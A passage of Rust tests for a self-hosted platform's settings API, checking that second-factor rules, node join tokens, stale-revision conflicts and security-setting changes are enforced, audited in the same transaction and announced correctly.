        use tower::ServiceExt;
        if !temps_test_utils::docker_available().await {
            eprintln!("Skipping second factor settings test: Docker unavailable");
            return;
        }
        let test_db = temps_test_utils::TestDatabase::with_migrations()
            .await
            .expect("test database");
        // Changing the rule is stored with an audit record, which names an
        // account that exists. This one has no second factor.
        sea_orm::ActiveModelTrait::insert(
            sea_orm::IntoActiveModel::<temps_entities::users::ActiveModel>::into_active_model(
                rotation_test_user(false),
            ),
            test_db.connection_arc().as_ref(),
        )
        .await
        .expect("the administrator who saves");
        let audit = Arc::new(IdentityAudit::default());
        let state = settings_test_state(test_db.connection_arc(), audit.clone());
        let rule_changes = || -> Vec<serde_json::Value> {
            let records = audit.0.lock().unwrap();
            records
                .iter()
                .filter(|(operation, _)| operation == "SECOND_FACTOR_RULES_UPDATED")
                .map(|(_, record)| serde_json::from_str(record).unwrap())
                .collect()
        };
        let save = |mfa_enabled: bool, body: serde_json::Value| {
            let state = state.clone();
            let request = axum::http::Request::builder()
                .method("PUT")
                .uri("/settings")
                .header(header::CONTENT_TYPE, "application/json")
                .extension(temps_auth::AuthContext::new_persisted_session(
                    rotation_test_user(mfa_enabled),
                    temps_auth::Role::Admin,
                    11,
                ))
                .extension(RequestMetadata {
                    ip_address: "127.0.0.1".to_string(),
                    user_agent: "test".to_string(),
                    headers: Default::default(),
                    visitor_id_cookie: None,
                    session_id_cookie: None,
                    base_url: "http://localhost".to_string(),
                    scheme: "http".to_string(),
                    host: "localhost".to_string(),
                    is_secure: false,
                })
                .body(axum::body::Body::from(body.to_string()))
                .unwrap();
            async move {
                let response = configure_routes()
                    .with_state(state)
                    .oneshot(request)
                    .await
                    .unwrap();
                let status = response.status();
                let body = axum::body::to_bytes(response.into_body(), 1 << 20)
                    .await
                    .unwrap();
                let body: serde_json::Value = serde_json::from_slice(&body).unwrap_or_default();
                (status, body)
            }
        };
        let required = || async {
            state
                .config_service
                .get_settings_uncached()
                .await
                .unwrap()
                .require_mfa_for_all_users
        };
        let on = serde_json::json!({ "require_mfa_for_all_users": true });
        let off = serde_json::json!({ "require_mfa_for_all_users": false });

        let (status, refused) = save(false, on.clone()).await;
        assert_eq!(status, StatusCode::CONFLICT, "{refused}");
        assert_eq!(refused["error_code"], "OWN_MFA_REQUIRED", "{refused}");
        assert_eq!(refused["field"], "require_mfa_for_all_users", "{refused}");

        assert!(!required().await, "nothing saved");

        // Their second factor was turned off after the request began.
        let (status, refused) = save(true, on.clone()).await;
        assert_eq!(status, StatusCode::CONFLICT, "{refused}");
        assert_eq!(refused["error_code"], "OWN_MFA_REQUIRED", "{refused}");
        assert!(!required().await, "nothing saved");
        assert!(rule_changes().is_empty());

        store_administrator_with_mfa(test_db.connection_arc().as_ref()).await;
        let (status, saved) = save(true, on).await;
        assert_eq!(status, StatusCode::OK, "{saved}");
        assert!(required().await);

        // Already on: an unrelated save does not trip over the rule.
        let (status, saved) =
            save(false, serde_json::json!({ "session_lifetime_hours": 24 })).await;
        assert_eq!(status, StatusCode::OK, "{saved}");
        assert!(required().await);

        let (status, saved) = save(false, off).await;
        assert_eq!(status, StatusCode::OK, "{saved}");
        assert!(!required().await);

        let changes: Vec<_> = rule_changes()
            .iter()
            .map(|change| {
                (
                    change["previous"]["require_mfa_for_all_users"].clone(),
                    change["new"]["require_mfa_for_all_users"].clone(),
                )
            })
            .collect();
        assert_eq!(
            changes,
            [(false.into(), true.into()), (true.into(), false.into())],
            "one record per change, none for the unrelated save"
        );

        // The records the security notifications announce, stored with each
        // change of the rule.
        let announced: Vec<serde_json::Value> = temps_entities::audit_logs::Entity::find()
            .filter(
                temps_entities::audit_logs::Column::OperationType
                    .eq(temps_core::security_events::SECURITY_SETTINGS_OPERATION),
            )
            .order_by_asc(temps_entities::audit_logs::Column::Id)
            .all(test_db.connection_arc().as_ref())
            .await
            .unwrap()
            .into_iter()
            .map(|row| {
                serde_json::from_str::<serde_json::Value>(&row.data).unwrap()["changes"].take()
            })
            .collect();
        assert_eq!(
            announced,
            [
                serde_json::json!({"require_mfa_for_all_users": {"from": false, "to": true}}),
                serde_json::json!({"require_mfa_for_all_users": {"from": true, "to": false}}),
            ]
        );
    }

    /// Asks for the second factor before the one action it expects.
    struct AskBefore(temps_core::SensitiveAction);

    #[temps_core::async_trait::async_trait]
    impl temps_core::SensitiveActionAuthorizer for AskBefore {
        async fn authorize(
            &self,
            action: &temps_core::SensitiveAction,
            _principal: &temps_core::SensitiveActionPrincipal,
        ) -> Result<
            temps_core::SensitiveActionDecision,
            temps_core::SensitiveActionAuthorizationError,
        > {
            assert_eq!(*action, self.0);
            Ok(temps_core::SensitiveActionDecision::RequireVerification {
                mfa_setup_required: false,
            })
        }
    }

    /// Both tokens that let a machine join wait for the second factor. No
    /// statement is prepared, so reaching the database would fail.
    #[tokio::test]
    async fn a_token_that_lets_a_machine_join_waits_for_the_second_factor() {
        use tower::ServiceExt;
        for uri in [
            "/settings/enrollment-tokens",
            "/settings/join-token/generate",
        ] {
            let db = sea_orm::MockDatabase::new(sea_orm::DatabaseBackend::Postgres);
            let mut state = Arc::into_inner(settings_test_state(
                Arc::new(db.into_connection()),
                Arc::new(NoopAuditLogger),
            ))
            .expect("the only handle");
            state.sensitive_action_authorizer =
                Arc::new(AskBefore(temps_core::SensitiveAction::CreateNodeToken));
            let request = axum::http::Request::post(uri)
                .header(header::CONTENT_TYPE, "application/json")
                .extension(temps_auth::AuthContext::new_persisted_session(
                    rotation_test_user(true),
                    temps_auth::Role::Admin,
                    11,
                ))
                .extension(RequestMetadata {
                    ip_address: "127.0.0.1".to_string(),
                    user_agent: "test".to_string(),
                    headers: Default::default(),
                    visitor_id_cookie: None,
                    session_id_cookie: None,
                    base_url: "http://localhost".to_string(),
                    scheme: "http".to_string(),
                    host: "localhost".to_string(),
                    is_secure: false,
                })
                .body(axum::body::Body::from("{}"))
                .unwrap();
            let response = configure_routes()
                .with_state(Arc::new(state))
                .oneshot(request)
                .await
                .unwrap();
            assert_eq!(
                response.status(),
                StatusCode::PRECONDITION_REQUIRED,
                "{uri}"
            );
        }
    }

    /// Tightening a sign-in rule is saved at once; loosening it asks for the
    /// second factor first and saves nothing until then. An idle limit out of
    /// range is refused.
    #[tokio::test]
    async fn loosening_a_sign_in_rule_asks_for_the_second_factor() {
        use tower::ServiceExt;
        if !temps_test_utils::docker_available().await {
            eprintln!("Skipping sign-in rule settings test: Docker unavailable");
            return;
        }
        let test_db = temps_test_utils::TestDatabase::with_migrations()
            .await
            .expect("test database");
        // Changing a rule is stored with an audit record, which names an
        // account that exists.
        sea_orm::ActiveModelTrait::insert(
            sea_orm::IntoActiveModel::<temps_entities::users::ActiveModel>::into_active_model(
                rotation_test_user(true),
            ),
            test_db.connection_arc().as_ref(),
        )
        .await
        .expect("the administrator who saves");
        let audit = Arc::new(IdentityAudit::default());
        let mut state =
            Arc::into_inner(settings_test_state(test_db.connection_arc(), audit.clone()))
                .expect("the only handle");
        state.sensitive_action_authorizer =
            Arc::new(AskBefore(temps_core::SensitiveAction::RelaxSignInRules));
        let state = Arc::new(state);
        let save = |body: serde_json::Value| {
            let state = state.clone();
            let request = axum::http::Request::builder()
                .method("PUT")
                .uri("/settings")
                .header(header::CONTENT_TYPE, "application/json")
                .extension(temps_auth::AuthContext::new_persisted_session(
                    rotation_test_user(true),
                    temps_auth::Role::Admin,
                    11,
                ))
                .extension(RequestMetadata {
                    ip_address: "127.0.0.1".to_string(),
                    user_agent: "test".to_string(),
                    headers: Default::default(),
                    visitor_id_cookie: None,
                    session_id_cookie: None,
                    base_url: "http://localhost".to_string(),
                    scheme: "http".to_string(),
                    host: "localhost".to_string(),
                    is_secure: false,
                })
                .body(axum::body::Body::from(body.to_string()))
                .unwrap();
            async move {
                let response = configure_routes()
                    .with_state(state)
                    .oneshot(request)
                    .await
                    .unwrap();
                let status = response.status();
                let body = axum::body::to_bytes(response.into_body(), 1 << 20)
                    .await
                    .unwrap();
                let body: serde_json::Value = serde_json::from_slice(&body).unwrap_or_default();
                (status, body)
            }
        };
        let stored = || async { state.config_service.get_settings_uncached().await.unwrap() };

        // The rule of a new installation, which waits for an administrator with
        // a second factor: a save that says nothing about it changes nothing.
        sea_orm::ActiveModelTrait::insert(
            temps_entities::settings::ActiveModel {
                id: sea_orm::Set(1),
                data: sea_orm::Set(
                    serde_json::json!({ "second_factor_awaits_administrator": true }),
                ),
                created_at: sea_orm::Set(chrono::Utc::now()),
                updated_at: sea_orm::Set(chrono::Utc::now()),
            },
            test_db.connection_arc().as_ref(),
        )
        .await
        .expect("the settings of a new installation");
        let (status, body) = save(serde_json::json!({ "session_lifetime_hours": 24 })).await;
        assert_eq!(status, StatusCode::OK, "{body}");
        assert!(stored().await.second_factor_awaits_administrator);
        let keep_off = serde_json::json!({ "second_factor_awaits_administrator": false });
        let (status, body) = save(keep_off).await;
        assert_eq!(status, StatusCode::PRECONDITION_REQUIRED, "{body}");
        assert!(stored().await.second_factor_awaits_administrator);

        let (status, body) = save(serde_json::json!({
            "session_idle_minutes": 30,
            "require_mfa_for_sensitive_actions": true,
        }))
        .await;
        assert_eq!(status, StatusCode::OK, "{body}");
        assert_eq!(stored().await.session_idle_minutes, Some(30));
        // The record says what was stored: the rule is on and waits no longer.
        let changes: Vec<serde_json::Value> = audit
            .0
            .lock()
            .unwrap()
            .iter()
            .filter(|(operation, _)| operation == "SECOND_FACTOR_RULES_UPDATED")
            .map(|(_, record)| serde_json::from_str(record).unwrap())
            .collect();
        assert_eq!(changes.len(), 1, "{changes:?}");
        for (side, waits, on) in [("previous", true, false), ("new", false, true)] {
            let rules = &changes[0][side];
            assert_eq!(rules["second_factor_awaits_administrator"], waits, "{side}");
            assert_eq!(rules["require_mfa_for_sensitive_actions"], on, "{side}");
        }

        for loosened in [
            // Back to waiting would be off: nothing starts the wait again.
            serde_json::json!({
                "require_mfa_for_sensitive_actions": false,
                "second_factor_awaits_administrator": true,
            }),
            serde_json::json!({ "session_idle_minutes": null }),
            serde_json::json!({ "session_idle_minutes": 60 }),
            serde_json::json!({ "require_mfa_for_sensitive_actions": false }),
        ] {
            let (status, body) = save(loosened.clone()).await;
            assert_eq!(
                status,
                StatusCode::PRECONDITION_REQUIRED,
                "{loosened}: {body}"
            );
            assert_eq!(body["action"], "relax_sign_in_rules", "{body}");
        }
        let unchanged = stored().await;
        assert_eq!(unchanged.session_idle_minutes, Some(30));
        assert!(unchanged.require_mfa_for_sensitive_actions);
        assert!(!unchanged.second_factor_awaits_administrator);

        let (status, body) = save(serde_json::json!({ "session_idle_minutes": 4 })).await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "{body}");
        assert_eq!(body["field"], "session_idle_minutes", "{body}");
    }

    #[tokio::test]
    async fn a_settings_save_from_a_stale_read_is_refused() {
        use tower::ServiceExt;
        if !temps_test_utils::docker_available().await {
            eprintln!("Skipping stale settings save test: Docker unavailable");
            return;
        }
        let test_db = temps_test_utils::TestDatabase::with_migrations()
            .await
            .expect("test database");
        // A changed security setting is saved only with its audit record, which
        // names an account that exists.
        sea_orm::ActiveModelTrait::insert(
            sea_orm::IntoActiveModel::<temps_entities::users::ActiveModel>::into_active_model(
                rotation_test_user(false),
            ),
            test_db.connection_arc().as_ref(),
        )
        .await
        .expect("the administrator who saves");
        let state = settings_test_state(test_db.connection_arc(), Arc::new(NoopAuditLogger));
        let call = |method: &str, body: Option<serde_json::Value>| {
            let state = state.clone();
            let request = axum::http::Request::builder()
                .method(method)
                .uri("/settings")
                .header(header::CONTENT_TYPE, "application/json")
                .extension(guard_principal(temps_auth::Role::Admin))
                .extension(RequestMetadata {
                    ip_address: "127.0.0.1".to_string(),
                    user_agent: "test".to_string(),
                    headers: Default::default(),
                    visitor_id_cookie: None,
                    session_id_cookie: None,
                    base_url: "http://localhost".to_string(),
                    scheme: "http".to_string(),
                    host: "localhost".to_string(),
                    is_secure: false,
                })
                .body(match body {
                    Some(body) => axum::body::Body::from(body.to_string()),
                    None => axum::body::Body::empty(),
                })
                .unwrap();
            async move {
                let response = configure_routes()
                    .with_state(state)
                    .oneshot(request)
                    .await
                    .unwrap();
                let status = response.status();
                let body = axum::body::to_bytes(response.into_body(), 1 << 20)
                    .await
                    .unwrap();
                let body: serde_json::Value = serde_json::from_slice(&body).unwrap_or_default();
                (status, body)
            }
        };

        let (status, read_by_a) = call("GET", None).await;
        assert_eq!(status, StatusCode::OK, "{read_by_a}");
        let revision_a = read_by_a["revision"]
            .as_str()
            .expect("revision")
            .to_string();
        let (_, read_by_b) = call("GET", None).await;
        assert_eq!(read_by_b["revision"], revision_a, "reading changes nothing");

        let (status, saved_by_b) = call(
            "PUT",
            Some(serde_json::json!({
                "preview_domain": "preview-b.example.test",
                "expected_revision": revision_a,
            })),
        )
        .await;
        assert_eq!(status, StatusCode::OK, "{saved_by_b}");
        let revision_b = saved_by_b["revision"]
            .as_str()
            .expect("new revision")
            .to_string();
        assert_ne!(revision_b, revision_a, "a save changes the revision");
        let (_, after_b) = call("GET", None).await;
        assert_eq!(
            after_b["revision"], revision_b,
            "the save returns what a read sees"
        );

        let (status, refused) = call(
            "PUT",
            Some(serde_json::json!({
                "preview_domain": read_by_a["preview_domain"],
                "require_mfa_for_admins": true,
                "expected_revision": revision_a,
            })),
        )
        .await;
        assert_eq!(status, StatusCode::CONFLICT, "{refused}");
        assert_eq!(refused["expected_revision"], revision_a);
        assert_eq!(refused["current_revision"], revision_b);
        let (_, after_refusal) = call("GET", None).await;
        assert_eq!(after_refusal["preview_domain"], "preview-b.example.test");
        assert_eq!(
            after_refusal["require_mfa_for_admins"], false,
            "nothing was saved"
        );
        assert_eq!(after_refusal["revision"], revision_b);

        let (status, invalid) = call(
            "PUT",
            Some(serde_json::json!({"require_mfa_for_admins": true, "expected_revision": 7})),
        )
        .await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "{invalid}");

        // Without a revision the save is unconditional (older clients).
        let (status, unconditional) = call(
            "PUT",
            Some(serde_json::json!({"require_mfa_for_admins": true})),
        )
        .await;
        assert_eq!(status, StatusCode::OK, "{unconditional}");
    }

    #[tokio::test]
    async fn platform_identity_settings_save_and_audit() {
        use tower::ServiceExt;
        let now = chrono::Utc::now();
        let row = temps_entities::settings::Model {
            id: 1,
            data: AppSettings::default().to_json(),
            created_at: now,
            updated_at: now,
        };
        let db = Arc::new(
            sea_orm::MockDatabase::new(sea_orm::DatabaseBackend::Sqlite)
                .append_query_results(vec![vec![row]; 8])
                .append_exec_results(vec![sea_orm::MockExecResult {
                    last_insert_id: 1,
                    rows_affected: 1,
                }])
                .into_connection(),
        );
        let audit = Arc::new(IdentityAudit::default());
        let state = settings_test_state(db, audit.clone());
        let request = axum::http::Request::builder()
            .method("PUT")
            .uri("/settings")
            .header(header::CONTENT_TYPE, "application/json")
            .extension(guard_principal(temps_auth::Role::Admin))
            .extension(RequestMetadata {
                ip_address: "127.0.0.1".to_string(),
                user_agent: "test".to_string(),
                headers: Default::default(),
                visitor_id_cookie: None,
                session_id_cookie: None,
                base_url: "http://localhost".to_string(),
                scheme: "http".to_string(),
                host: "localhost".to_string(),
                is_secure: false,
            })
            .body(axum::body::Body::from(
                r#"{"expose_platform_identity":true}"#,
            ))
            .unwrap();
        let response = configure_routes()
            .with_state(state.clone())
            .oneshot(request)
            .await
            .unwrap();
        let status = response.status();
        let body = axum::body::to_bytes(response.into_body(), 65536)
            .await
            .unwrap();
        assert_eq!(status, StatusCode::OK, "{}", String::from_utf8_lossy(&body));
        assert!(state
            .config_service
            .get_settings()
            .await
            .unwrap()
            .expose_platform_identity());
        assert!(audit.0.lock().unwrap().iter().any(|(event, payload)| {
            let payload: serde_json::Value = serde_json::from_str(payload).unwrap();
            event == "PLATFORM_IDENTITY_EXPOSURE_UPDATED"
                && payload["previous_enabled"] == false
                && payload["new_enabled"] == true
        }));
    }

    /// Security records published to the notifier.
    #[derive(Default)]
    struct PublishedEvents(std::sync::Mutex<Vec<temps_core::AuditedEvent>>);

    impl temps_core::AuditEventSink for PublishedEvents {
        fn accepts(&self, _operation_type: &str) -> bool {
            true
        }

        fn offer(&self, event: temps_core::AuditedEvent) {
            self.0.lock().unwrap().push(event);
        }
    }

    struct SettingsSave {
        status: StatusCode,
        body: serde_json::Value,
        /// What went through the ordinary audit logger.
        audited: Vec<(String, String)>,
        /// What the notifier was offered.
        published: Vec<temps_core::AuditedEvent>,
        /// The statements of the transaction that wrote the settings; none
        /// when no attempt got that far.
        transaction: Vec<String>,
        /// Every statement of the save, the refused attempts included.
        statements: Vec<String>,
    }

    impl SettingsSave {
        /// How many statements of the whole save start with `start`.
        fn count(&self, start: &str) -> usize {
            self.statements
                .iter()
                .filter(|sql| sql.starts_with(start))
                .count()
        }
    }

    /// Settings reads a save makes before it writes the record of a changed
    /// security setting, the updated row included.
    const SETTINGS_READS_BEFORE_RECORD: usize = 4;

    /// Reads of an attempt refused because the row had moved: the settings it
    /// merges onto, one check before its transaction, and the row under the
    /// write lock.
    const SETTINGS_READS_OF_A_REFUSED_ATTEMPT: usize = 3;

    /// [`save_settings_while_they_change`] with nobody else saving.
    async fn save_settings(
        payload: &'static str,
        record: Result<(), sea_orm::DbErr>,
    ) -> SettingsSave {
        save_settings_while_they_change(payload, record, 0).await
    }

    /// Save `payload` over the default settings as an administrator, on a
    /// database that stores the security record or refuses it, and whose
    /// settings somebody else saves during each of the first `moves` attempts.
    async fn save_settings_while_they_change(
        payload: &'static str,
        record: Result<(), sea_orm::DbErr>,
        moves: usize,
    ) -> SettingsSave {
        // No two reads agree while the settings keep changing.
        let changing = (0..moves * SETTINGS_READS_OF_A_REFUSED_ATTEMPT)
            .map(|save| AppSettings {
                external_url: Some(format!("https://save-{save}.example.test")),
                ..AppSettings::default()
            })
            .collect();
        save_settings_after_reading(payload, record, changing, SETTINGS_READS_BEFORE_RECORD).await
    }

    /// Save `payload` on a database whose first reads of the settings return
    /// `first_reads`, and the `other_reads` before the record the defaults.
    async fn save_settings_after_reading(
        payload: &'static str,
        record: Result<(), sea_orm::DbErr>,
        first_reads: Vec<AppSettings>,
        other_reads: usize,
    ) -> SettingsSave {
        use sea_orm::MockExecResult;
        use tower::ServiceExt;
        let now = chrono::Utc::now();
        let row_with = |settings: AppSettings| temps_entities::settings::Model {
            id: 1,
            data: settings.to_json(),
            created_at: now,
            updated_at: now,
        };
        let row = || row_with(AppSettings::default());
        let changing = first_reads
            .into_iter()
            .map(|settings| vec![row_with(settings)]);
        let stored = |last_insert_id| MockExecResult {
            last_insert_id,
            rows_affected: 1,
        };
        let changes_security = payload.contains("require_m");
        let mut db = sea_orm::MockDatabase::new(sea_orm::DatabaseBackend::Sqlite)
            .append_query_results(changing)
            .append_query_results(vec![vec![row()]; other_reads])
            .append_exec_results([stored(1)]);
        if changes_security {
            db = match record {
                Ok(()) => db
                    .append_exec_results([stored(31)])
                    .append_query_results([vec![temps_entities::audit_logs::Model {
                        id: 31,
                        user_id: Some(71),
                        user_agent: "test".to_string(),
                        operation_type: "SECURITY_SETTINGS_UPDATED".to_string(),
                        ip_address_id: None,
                        audit_date: now,
                        created_at: now,
                        data: "{}".to_string(),
                    }]]),
                Err(error) => db.append_exec_errors([error]),
            };
        }
        let db = Arc::new(
            db.append_query_results(vec![vec![row()]; 8])
                .into_connection(),
        );
        let audit = Arc::new(IdentityAudit::default());
        let published = Arc::new(PublishedEvents::default());
        let tap = Arc::new(temps_core::AuditEventTap::new());
        tap.install(published.clone()).unwrap();
        let mut state = settings_test_state(db.clone(), audit.clone());
        let writable = Arc::get_mut(&mut state).unwrap();
        writable.security_audit_service = Arc::new(
            Arc::try_unwrap(security_audit_over(db.clone()))
                .unwrap_or_else(|_| panic!("the writer is not shared yet"))
                .with_event_tap(tap),
        );
        let request = axum::http::Request::builder()
            .method("PUT")
            .uri("/settings")
            .header(header::CONTENT_TYPE, "application/json")
            .extension(guard_principal(temps_auth::Role::Admin))
            .extension(RequestMetadata {
                ip_address: "127.0.0.1".to_string(),
                user_agent: "test".to_string(),
                headers: Default::default(),
                visitor_id_cookie: None,
                session_id_cookie: None,
                base_url: "http://localhost".to_string(),
                scheme: "http".to_string(),
                host: "localhost".to_string(),
                is_secure: false,
            })
            .body(axum::body::Body::from(payload))
            .unwrap();
        let response = configure_routes()
            .with_state(state)
            .oneshot(request)
            .await
            .unwrap();
        let status = response.status();
        let body = axum::body::to_bytes(response.into_body(), 65536)
            .await
            .unwrap();
        let transactions = Arc::try_unwrap(db)
            .unwrap_or_else(|_| panic!("the save has finished"))
            .into_transaction_log()
            .into_iter()
            .map(|transaction| {
                transaction
                    .statements()
                    .iter()
                    .map(|statement| statement.sql.clone())
                    .collect::<Vec<_>>()
            })
            .collect::<Vec<_>>();
        let transaction = transactions
            .iter()
            .find(|sql| position(sql, "UPDATE \"settings\"").is_some())
            .cloned()
            .unwrap_or_default();
        let audited = audit.0.lock().unwrap().clone();
        let published = published.0.lock().unwrap().clone();
        SettingsSave {
            status,
            body: serde_json::from_slice(&body).unwrap(),
            audited,
            published,
            transaction,
            statements: transactions.concat(),
        }
    }

    fn position(sql: &[String], start: &str) -> Option<usize> {
        sql.iter().position(|sql| sql.starts_with(start))
    }

    /// `SETTINGS_UPDATED` says only that somebody saved. Turning off a
    /// setting that decides how accounts and nodes authenticate is recorded
    /// on its own, inside the transaction that saves it, and announced once
    /// that is committed.
    #[tokio::test]
    async fn changing_a_security_setting_is_recorded_in_the_same_transaction() {
        let save = save_settings(
            r#"{"require_mfa_for_admins":true,"multi_node":{"require_mtls":false,"legacy_shared_token_enabled":false}}"#,
            Ok(()),
        )
        .await;

        assert_eq!(save.status, StatusCode::OK, "{}", save.body);
        let sql = &save.transaction;
        let update = position(sql, "UPDATE \"settings\"").unwrap();
        let record = position(sql, "INSERT INTO \"audit_logs\"")
            .unwrap_or_else(|| panic!("not recorded in the settings transaction: {sql:?}"));
        let commit = position(sql, "COMMIT").unwrap();
        assert!(update < record && record < commit, "{sql:?}");
        assert_eq!(save.published.len(), 1);
        assert_eq!(save.published[0].audit_log_id, 31);
        assert_eq!(
            save.published[0].operation_type,
            "SECURITY_SETTINGS_UPDATED"
        );
        // Written once: not again through the ordinary logger.
        assert!(!save
            .audited
            .iter()
            .any(|(event, _)| event == "SECURITY_SETTINGS_UPDATED"));
    }

    /// Somebody else says that the rule of a new installation stays off while
    /// this save, which turns it on, is being prepared. The record starts from
    /// what the save replaced and not from what it had read.
    #[tokio::test]
    async fn the_second_factor_record_starts_from_the_replaced_settings() {
        let waiting = AppSettings {
            second_factor_awaits_administrator: true,
            ..AppSettings::default()
        };
        let save = save_settings_after_reading(
            r#"{"require_mfa_for_sensitive_actions":true}"#,
            Ok(()),
            vec![waiting],
            SETTINGS_READS_BEFORE_RECORD - 1,
        )
        .await;

        assert_eq!(save.status, StatusCode::OK, "{}", save.body);
        let (_, record) = save
            .audited
            .iter()
            .find(|(event, _)| event == "SECOND_FACTOR_RULES_UPDATED")
            .unwrap_or_else(|| panic!("not recorded: {:?}", save.audited));
        let record: serde_json::Value = serde_json::from_str(record).unwrap();
        assert_eq!(
            record["previous"]["second_factor_awaits_administrator"], false,
            "{record}"
        );
        assert_eq!(
            record["new"]["require_mfa_for_sensitive_actions"], true,
            "{record}"
        );
    }

    /// The record is the evidence and the alert. When it cannot be written
    /// the setting does not change, the client is told so, and nobody is
    /// told of a change that did not happen.
    #[tokio::test]
    async fn a_security_setting_that_cannot_be_recorded_is_not_changed() {
        let save = save_settings(
            r#"{"require_mfa_for_admins":true}"#,
            Err(sea_orm::DbErr::Custom(
                "audit store unavailable".to_string(),
            )),
        )
        .await;

        assert_eq!(save.status, StatusCode::INTERNAL_SERVER_ERROR);
        assert_eq!(
            save.body["type"],
            "https://temps.sh/probs/security-settings-change-not-recorded"
        );
        assert!(
            !save.body.to_string().contains("audit store unavailable"),
            "{}",
            save.body
        );
        assert!(position(&save.transaction, "ROLLBACK").is_some());
        assert!(position(&save.transaction, "COMMIT").is_none());
        assert!(save.published.is_empty());
        assert!(save.audited.is_empty(), "{:?}", save.audited);
    }

    #[tokio::test]
    async fn a_save_that_leaves_the_security_settings_alone_records_no_security_event() {
        let save = save_settings(r#"{"expose_platform_identity":true}"#, Ok(())).await;

        assert_eq!(save.status, StatusCode::OK, "{}", save.body);
        assert!(save
            .audited
            .iter()
            .any(|(event, _)| event == "SETTINGS_UPDATED"));
        assert!(position(&save.transaction, "COMMIT").is_some());
        assert_eq!(save.count("INSERT INTO \"audit_logs\""), 0);
        assert!(save.published.is_empty(), "{:?}", save.published);
    }

    /// Somebody else saved while this one was being prepared, so it is merged
    /// and tried again. Only the attempt that changes the setting records it:
    /// the refused ones write no record, not even one that is rolled back.
    #[tokio::test]
    async fn a_security_change_saved_on_a_later_attempt_is_recorded_once() {
        let last = SETTINGS_SAVE_ATTEMPTS - 1;
        for refused in [1, last] {
            let save = save_settings_while_they_change(
                r#"{"require_mfa_for_admins":true}"#,
                Ok(()),
                refused,
            )
            .await;

            assert_eq!(save.status, StatusCode::OK, "{}", save.body);
            assert_eq!(save.count("ROLLBACK"), refused, "{:?}", save.statements);
            assert_eq!(save.count("COMMIT"), 1);
            assert_eq!(save.count("UPDATE \"settings\""), 1);
            assert_eq!(
                save.count("INSERT INTO \"audit_logs\""),
                1,
                "one record for one change: {:?}",
                save.statements
            );
            assert!(
                position(&save.transaction, "INSERT INTO \"audit_logs\"").is_some(),
                "recorded with the change: {:?}",
                save.transaction
            );
            assert_eq!(save.published.len(), 1, "{:?}", save.published);
            assert_eq!(save.published[0].audit_log_id, 31);
            assert_eq!(
                save.audited
                    .iter()
                    .filter(|(event, _)| event == "SETTINGS_UPDATED")
                    .count(),
                1,
                "{:?}",
                save.audited
            );
        }
    }

    /// The settings changed during every attempt: nothing is saved, so there
    /// is nothing to record or to announce.
    #[tokio::test]
    async fn a_security_change_that_is_finally_refused_is_not_recorded() {
        let save = save_settings_while_they_change(
            r#"{"require_mfa_for_admins":true}"#,
            Ok(()),
            SETTINGS_SAVE_ATTEMPTS,
        )
        .await;

        assert_eq!(save.status, StatusCode::CONFLICT, "{}", save.body);
        assert_eq!(save.body["title"], "Settings Kept Changing");
        assert_eq!(save.count("ROLLBACK"), SETTINGS_SAVE_ATTEMPTS);
        for write in ["COMMIT", "UPDATE", "INSERT"] {
            assert_eq!(save.count(write), 0, "{write}: {:?}", save.statements);
        }
        assert!(save.published.is_empty(), "{:?}", save.published);
        assert!(save.audited.is_empty(), "{:?}", save.audited);
    }

    /// The stored record names each setting with both values, and is an event
    /// the security notifications announce.
    #[test]
    fn the_security_settings_record_names_both_values_and_is_announced() {
        let previous = AppSettings {
            require_mfa_for_all_users: true,
            ..AppSettings::default()
        };
        let mut next = previous.clone();
        next.require_mfa_for_admins = true;
        next.require_mfa_for_all_users = false;
        next.multi_node.require_mtls = false;
        next.multi_node.legacy_shared_token_enabled = false;
        let values = temps_config::SecuritySettingValues::of;
        let audit = SecuritySettingsUpdatedAudit {
            context: AuditContext {
                user_id: 71,
                ip_address: None,
                user_agent: "test".to_string(),
            },
            changes: security_setting_changes(values(&previous), values(&next)),
        };
        let operation = audit.operation_type();
        let payload = AuditOperation::serialize(&audit).unwrap();
        let stored: serde_json::Value = serde_json::from_str(&payload).unwrap();
        assert_eq!(
            stored["changes"],
            serde_json::json!({
                "multi_node.legacy_shared_token_enabled": {"from": true, "to": false},
                "multi_node.require_mtls": {"from": true, "to": false},
                "require_mfa_for_admins": {"from": false, "to": true},
                "require_mfa_for_all_users": {"from": true, "to": false},
            })
        );
        let event =
            temps_core::security_events::classify_security_event(&operation, Some(71), &payload)
                .unwrap()
                .expect("a security settings change is a security event");
        assert_eq!(event.rule.key, "security_settings_changed");
        assert_eq!(event.details.len(), 1);
        assert_eq!(event.details[0].0, "Changes");
        assert_eq!(
            event.details[0].1,
            "multi_node.legacy_shared_token_enabled: {from: yes, to: no}, \
             multi_node.require_mtls: {from: yes, to: no}, \
             require_mfa_for_admins: {from: no, to: yes}, \
             require_mfa_for_all_users: {from: yes, to: no}"
        );
    }

    #[test]
    fn a_change_of_the_sensitive_actions_rule_is_announced() {
        let next = AppSettings {
            require_mfa_for_sensitive_actions: true,
            ..AppSettings::default()
        };
        let values = temps_config::SecuritySettingValues::of;
        let audit = SecuritySettingsUpdatedAudit {
            context: AuditContext {
                user_id: 71,
                ip_address: None,
                user_agent: "test".to_string(),
            },
            changes: security_setting_changes(values(&AppSettings::default()), values(&next)),
        };
        let event = temps_core::security_events::classify_security_event(
            &audit.operation_type(),
            Some(71),
            &AuditOperation::serialize(&audit).unwrap(),
        )
        .unwrap()
        .expect("a security settings change is a security event");
        assert_eq!(event.rule.key, "security_settings_changed");
        assert_eq!(
            event.details[0].1,
            "require_mfa_for_sensitive_actions: {from: no, to: yes}"
        );
    }

    #[test]
    fn only_the_security_settings_that_differ_are_reported() {
        let previous = AppSettings::default();
        let values = temps_config::SecuritySettingValues::of;
        assert!(security_setting_changes(values(&previous), values(&previous)).is_empty());

        let mut next = previous.clone();
        next.multi_node.require_mtls = !previous.multi_node.require_mtls;
        next.preview_domain = "preview.example.test".to_string();

        let changes = security_setting_changes(values(&previous), values(&next));
        assert_eq!(
            changes.into_iter().collect::<Vec<_>>(),
            vec![(
                "multi_node.require_mtls",
                SecuritySettingChange {
                    from: previous.multi_node.require_mtls,
                    to: next.multi_node.require_mtls,
                }
            )]
        );
    }

    #[tokio::test]
    async fn unrouted_host_settings_validate_authorize_and_audit() {
        use tower::ServiceExt;
        for (role, payload, expected) in [
            (
                temps_auth::Role::Reader,
                r#"{"unrouted_hosts":{"block":false}}"#,
                StatusCode::FORBIDDEN,
            ),
            (
                temps_auth::Role::Admin,
